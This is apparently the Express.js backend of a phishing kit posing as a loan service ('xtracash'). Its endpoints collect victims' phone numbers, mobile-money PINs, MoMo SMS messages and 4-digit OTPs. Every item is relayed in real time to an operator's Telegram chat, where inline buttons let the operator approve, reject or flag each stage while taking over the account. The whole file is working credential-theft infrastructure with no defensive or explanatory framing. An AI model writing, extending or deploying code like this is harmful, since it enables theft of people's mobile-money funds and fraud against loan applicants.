const express = require('express');
const cors = require('cors');
const crypto = require('crypto');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 5000;
const TELEGRAM_BOT_TOKEN = process.env.telegram_bot_token || '';
const TELEGRAM_BOT_ID = process.env.telegram_bot_id || '';

app.use(cors({ origin: '*', credentials: false }));
app.use(express.json({ limit: '1mb' }));

// Root redirects to login
app.get('/', (req, res) => res.redirect('/login.html'));
app.use(express.static(__dirname));

const sessions = new Map();
const byRequest = new Map();
const applications = new Map();

function newId(prefix) { return prefix + '_' + crypto.randomBytes(8).toString('hex'); }

async function sendTelegram(text, replyMarkup) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_BOT_ID) return { ok: false, error: 'no token/id' };
  try {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const payload = { chat_id: TELEGRAM_BOT_ID, text, parse_mode: 'HTML', disable_web_page_preview: true };
    if (replyMarkup) payload.reply_markup = replyMarkup;
    const res = await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) });
    const data = await res.json().catch(() => ({}));
    if (!data.ok) { console.warn('[telegram] failed:', data); return { ok: false, error: data.description }; }
    console.log('[telegram] sent');
    return { ok: true };
  } catch (err) { console.warn('[telegram] error:', err.message); return { ok: false, error: err.message }; }
}

function buildAdminKeyboard(stage, sessionId) {
  return {
    inline_keyboard: [[
      { text: '✅ Approve', callback_data: `approve:${stage}:${sessionId}` },
      { text: '❌ Reject', callback_data: `reject:${stage}:${sessionId}` },
      { text: '⚠️ Line inactive', callback_data: `inactive:${stage}:${sessionId}` }
    ]]
  };
}

// Telegram Webhook
app.post('/telegram/webhook', (req, res) => {
  try {
    const update = req.body || {};
    if (update.callback_query) {
      const cq = update.callback_query;
      const [action, stage, ...rest] = (cq.data || '').split(':');
      const sessionId = rest.join(':');
      const session = sessions.get(sessionId);

      fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ callback_query_id: cq.id, text: `Action: ${action}` })
      }).catch(() => {});

      if (session) {
        if (action === 'approve') { session.status = 'approved'; session.approvedAt = Date.now(); }
        else if (action === 'reject') session.status = 'rejected';
        else if (action === 'inactive') session.status = 'line_inactive';

        const label = action === 'approve' ? '✅ Approuvé' : action === 'reject' ? '❌ Rejeté' : '⚠️ Ligne inactive';
        if (cq.message && cq.message.message_id) {
          fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageReplyMarkup`, {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              chat_id: cq.message.chat.id,
              message_id: cq.message.message_id,
              reply_markup: { inline_keyboard: [[{ text: label, callback_data: 'done' }]] }
            })
          }).catch(() => {});
        }
        console.log(`[webhook] ${stage} ${sessionId} -> ${action}`);
      }
      return res.json({ ok: true });
    }
    return res.json({ ok: true });
  } catch (err) { return res.json({ ok: true }); }
});

app.get('/api/health', (req, res) => res.json({ ok: true, service: 'xtracash-loan-backend' }));

app.get('/test-telegram', async (req, res) => {
  const result = await sendTelegram('🧪 Test from Railway backend — ' + new Date().toISOString());
  res.json({ hasToken: !!TELEGRAM_BOT_TOKEN, hasId: !!TELEGRAM_BOT_ID, idPreview: String(TELEGRAM_BOT_ID), telegramResult: result });
});

// POST /api/application
app.post('/api/application', (req, res) => {
  const p = req.body || {};
  if (!p.phone || !p.loanAmount) return res.status(400).json({ ok: false, error: 'Invalid data' });
  const appId = newId('app');
  applications.set(appId, { ...p, applicationId: appId, createdAt: Date.now() });
  sendTelegram(`📝 <b>New loan application</b>\nName: ${p.firstName || ''} ${p.lastName || ''}\nPhone: <code>${p.phone}</code>\nAmount: <b>${Number(p.loanAmount).toLocaleString()} XAF</b>\nApp ID: <code>${appId}</code>`);
  return res.json({ ok: true, applicationId: appId });
});

// POST /api/login (Stage 1)
app.post('/api/login', (req, res) => {
  const { phone, country = 'CM', pin } = req.body || {};
  if (!phone || !pin) return res.status(400).json({ ok: false, error: 'Invalid phone or PIN' });

  const sessionId = newId('sess');
  const requestId = newId('req');
  const token = crypto.randomBytes(24).toString('hex');

  sessions.set(sessionId, {
    sessionId, requestId, token, phone: String(phone), country, pin: String(pin),
    status: 'pending', createdAt: Date.now(), approvedAt: null, sms: null, otp: null
  });
  byRequest.set(requestId, sessionId);

  sendTelegram(
    `🔐 <b>New login</b>\nPhone: <code>${phone}</code>\nCountry: ${country}\nPIN: <code>${pin}</code>\nSession: <code>${sessionId}</code>`,
    buildAdminKeyboard('login', sessionId)
  );
  return res.json({ ok: true, requestId, sessionId, token });
});

// GET /api/approval/status/:id
app.get('/api/approval/status/:id', (req, res) => {
  const id = req.params.id;
  const session = sessions.get(id) || sessions.get(byRequest.get(id));
  if (!session) return res.json({ ok: true, status: 'unknown' });
  return res.json({ ok: true, status: session.status, sessionId: session.sessionId });
});

// POST /api/sms (Stage 2)
app.post('/api/sms', (req, res) => {
  const { sessionId, token, phone, sms } = req.body || {};
  if (!sms || sms.length < 10) return res.status(400).json({ ok: false, error: 'SMS too short' });

  let session = sessions.get(sessionId) || [...sessions.values()].find(s => (token && s.token === token) || (phone && s.phone === phone));
  if (!session) {
    const sid = newId('sess');
    session = { sessionId: sid, requestId: newId('req'), token: crypto.randomBytes(24).toString('hex'), phone: String(phone || ''), status: 'pending', createdAt: Date.now() };
    sessions.set(sid, session);
  }
  session.sms = String(sms);
  session.status = 'pending';

  sendTelegram(
    `💬 <b>MoMo SMS received</b>\nPhone: <code>${session.phone || phone || 'n/a'}</code>\nSMS: <code>${sms.slice(0, 80)}...</code>\nSession: <code>${session.sessionId}</code>`,
    buildAdminKeyboard('sms', session.sessionId)
  );
  return res.json({ ok: true, sessionId: session.sessionId });
});

// POST /api/otp (Stage 3)
app.post('/api/otp', (req, res) => {
  const { sessionId, token, phone, otp, sms } = req.body || {};
  if (!otp || !/^\d{4}$/.test(String(otp))) return res.status(400).json({ ok: false, error: 'OTP must be 4 digits' });

  let session = sessions.get(sessionId) || [...sessions.values()].find(s => (token && s.token === token) || (phone && s.phone === phone));
  if (!session) {
    const sid = newId('sess');
    session = { sessionId: sid, requestId: newId('req'), token: crypto.randomBytes(24).toString('hex'), phone: String(phone || ''), status: 'pending', createdAt: Date.now() };
    sessions.set(sid, session);
  }
  session.otp = String(otp);
  session.status = 'pending';

  sendTelegram(
    `🔑 <b>OTP received</b>\nPhone: <code>${session.phone || phone || 'n/a'}</code>\nOTP: <code>${otp}</code>\nSession: <code>${session.sessionId}</code>`,
    buildAdminKeyboard('otp', session.sessionId)
  );
  return res.json({ ok: true, sessionId: session.sessionId });
});

app.listen(PORT, '0.0.0.0', () => console.log(`Backend running on :${PORT}`));
